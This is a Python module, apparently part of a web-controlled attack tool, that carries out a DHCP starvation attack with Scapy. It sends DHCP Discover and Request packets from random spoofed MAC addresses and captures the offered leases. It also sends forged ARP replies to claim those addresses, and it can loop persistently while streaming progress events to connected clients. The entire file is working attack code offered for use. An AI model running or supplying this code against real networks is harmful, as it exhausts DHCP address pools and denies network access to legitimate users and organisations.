"""
DHCP Starvation Attack Module
Refactored from original script with real-time event emission
"""

from scapy.all import *
from scapy.layers.dhcp import BOOTP, DHCP
from scapy.layers.inet import IP, UDP
from scapy.layers.l2 import Ether, ARP
import random
import threading
from app.attack_manager import attack_manager


def emit_event(event_type, message, details=None):
    """Emit event to both manager and SocketIO"""
    from app import socketio
    
    event = attack_manager.add_event(event_type, message, details)
    
    # Emit to all connected clients
    socketio.emit('attack_event', event)
    
    # Also emit updated stats
    socketio.emit('attack_stats', attack_manager.stats)


def dhcp_discover(spoofed_mac, i_face):
    """
    Send DHCP discover from the spoofed MAC address (broadcast)
    """
    try:
        ip_dest = '255.255.255.255'
        mac_dest = "ff:ff:ff:ff:ff:ff"
        
        # MAC to bytes (6 bytes)
        mac_bytes = bytes.fromhex(str(spoofed_mac).replace(':', ''))
        # CHADDR must be 16 bytes (6 bytes MAC + 10 bytes padding)
        chaddr = mac_bytes + b'\x00' * 10
        
        dsc = Ether(src=str(spoofed_mac), dst=mac_dest, type=0x0800)
        dsc /= IP(src='0.0.0.0', dst=ip_dest)
        dsc /= UDP(sport=68, dport=67)
        dsc /= BOOTP(chaddr=chaddr,
                     xid=random.randint(1, 1000000000),
                     flags=0x8000) # Broadcast flag
        
        # Add Client-ID (Option 61) - vital for some DHCP servers
        dsc /= DHCP(options=[("message-type", "discover"), 
                             ("client_id", b'\x01' + mac_bytes), # \x01 is for Ethernet type
                             "end"])
        
        sendp(dsc, iface=i_face, verbose=False)
        
        attack_manager.increment_stat('discovers_sent')
        emit_event('discover', f'DHCP Discover sent: {spoofed_mac}', 
                  {'mac': str(spoofed_mac), 'interface': i_face})
        
    except Exception as e:
        emit_event('error', f'Error sending DHCP Discover: {str(e)}')


def dhcp_request(req_ip, spoofed_mac, server_ip, i_face):
    """
    Send DHCP request for a specific IP from the spoofed MAC address (broadcast)
    """
    try:
        ip_dest = '255.255.255.255'
        mac_dest = "ff:ff:ff:ff:ff:ff"
        
        # MAC to bytes
        mac_bytes = bytes.fromhex(str(spoofed_mac).replace(':', ''))
        chaddr = mac_bytes + b'\x00' * 10
        
        req = Ether(src=str(spoofed_mac), dst=mac_dest)
        req /= IP(src="0.0.0.0", dst=ip_dest)
        req /= UDP(sport=68, dport=67)
        req /= BOOTP(chaddr=chaddr,
                     xid=random.randint(1, 1000000000),
                     flags=0x8000) # Broadcast flag
        
        req /= DHCP(options=[("message-type", "request"),
                             ("server_id", server_ip),
                             ("requested_addr", req_ip),
                             ("client_id", b'\x01' + mac_bytes),
                             "end"])
        
        sendp(req, iface=i_face, verbose=False)
        
        attack_manager.increment_stat('requests_sent')
        emit_event('request', f'DHCP Request sent: {req_ip}', 
                  {'ip': req_ip, 'mac': str(spoofed_mac), 'server': server_ip})
        
    except Exception as e:
        emit_event('error', f'Error sending DHCP Request: {str(e)}')


def arp_reply(src_ip, source_mac, server_ip, server_mac, i_face):
    """
    Send ARP reply to claim the IP address
    
    :param src_ip: Source IP address
    :param source_mac: Source MAC address
    :param server_ip: DHCP server IP
    :param server_mac: DHCP server MAC
    :param i_face: Network interface
    """
    try:
        reply = ARP(op=2, hwsrc=str(source_mac), psrc=src_ip, 
                   hwdst=server_mac, pdst=server_ip)
        send(reply, iface=i_face, verbose=False)
        
        attack_manager.increment_stat('arp_replies_sent')
        emit_event('arp', f'ARP Reply sent for IP {src_ip}', 
                  {'ip': src_ip, 'mac': str(source_mac)})
        
    except Exception as e:
        emit_event('error', f'Error sending ARP Reply: {str(e)}')


def starve(target_ip=None, i_face=None, persistent=False):
    """
    Perform the actual DHCP starvation by generating a DHCP handshake with fake MAC addresses
    
    :param target_ip: the IP of the targeted DHCP server, if None then auto-detect
    :param i_face: the system's network interface for the attack
    :param persistent: a flag indicating if the attack is persistent or temporary
    """
    cur_ip = None
    server_mac = None
    
    emit_event('info', f'Starting DHCP starvation attack on interface {i_face}', 
              {'interface': i_face, 'target': target_ip or 'auto-detect', 'persistent': persistent})
    
    # Get server MAC if target IP is specified
    if target_ip:
        try:
            emit_event('info', f'Resolving MAC address for target {target_ip}')
            arp_response = sr1(ARP(op=1, pdst=str(target_ip)), timeout=3, verbose=False)
            if arp_response:
                server_mac = arp_response[ARP].hwsrc
                emit_event('success', f'Target server MAC resolved: {server_mac}', 
                          {'server_ip': target_ip, 'server_mac': server_mac})
            else:
                emit_event('warning', f'Could not resolve MAC for {target_ip}')
        except Exception as e:
            emit_event('error', f'Error resolving target MAC: {str(e)}')
    
    while not attack_manager.should_stop():
        try:
            counter = 0
            mac = RandMAC()
            
            # Send DHCP discover
            dhcp_discover(spoofed_mac=mac, i_face=i_face)
            
            while not attack_manager.should_stop():
                if persistent:
                    # Persistent mode: retry indefinitely with shorter timeout
                    p = sniff(count=1, filter="udp and (port 67 or 68)", timeout=1, iface=i_face)
                    if not len(p):
                        emit_event('info', 'Searching for DHCP offer...')
                        dhcp_discover(spoofed_mac=mac, i_face=i_face)
                        continue
                else:
                    # Non-persistent mode: retry 3 times max
                    p = sniff(count=1, filter="udp and (port 67 or 68)", timeout=1, iface=i_face)
                    if not len(p):
                        if counter >= 3:
                            emit_event('info', 'No response after 3 attempts')
                            break
                        counter += 1
                        emit_event('warning', f'Retry {counter}/3...')
                        dhcp_discover(spoofed_mac=mac, i_face=i_face)
                        continue
                
                # Check if the answer is a DHCP offer
                if DHCP in p[0]:
                    if p[0][DHCP].options[0][1] == 2:  # DHCP Offer
                        ip = p[0][BOOTP].yiaddr
                        src = p[0][IP].src
                        
                        # Auto-detect server if not specified
                        if not target_ip and src != cur_ip:
                            cur_ip = src
                            try:
                                arp_response = sr1(ARP(op=1, pdst=str(src)), timeout=2, verbose=False)
                                if arp_response:
                                    server_mac = arp_response[ARP].hwsrc
                                    emit_event('success', f'Auto-detected DHCP server: {src}', 
                                             {'server_ip': src, 'server_mac': server_mac})
                            except:
                                pass
                        
                        # Check if offer is from target server
                        if src == target_ip or not target_ip:
                            emit_event('success', f'DHCP Offer received: {ip} from {src}', 
                                     {'offered_ip': ip, 'server_ip': src, 'mac': str(mac)})
                            attack_manager.increment_stat('ips_acquired')
                            break
                        else:
                            emit_event('info', f'Ignoring offer from {src} (not target)')
                            continue
            
            if attack_manager.should_stop():
                break
            
            # Send DHCP request for the offered IP
            server_to_use = target_ip if target_ip else cur_ip
            if server_to_use:
                dhcp_request(req_ip=str(ip), spoofed_mac=mac, 
                           server_ip=str(server_to_use), i_face=i_face)
                
                # Send ARP reply if we have server MAC
                if server_mac:
                    arp_reply(src_ip=str(ip), source_mac=mac, 
                            server_ip=str(server_to_use), server_mac=server_mac, i_face=i_face)
        
        except Exception as e:
            emit_event('error', f'Attack loop error: {str(e)}')
            if not persistent:
                break
    
    emit_event('info', 'Attack stopped')


def run_attack_thread(interface, target_ip, persistent):
    """Run the attack in a separate thread"""
    attack_manager.attack_thread = threading.current_thread()
    
    try:
        starve(target_ip=target_ip, i_face=interface, persistent=persistent)
    except Exception as e:
        emit_event('error', f'Fatal error in attack thread: {str(e)}')
    finally:
        attack_manager.is_running = False
        emit_event('info', 'Attack thread terminated')
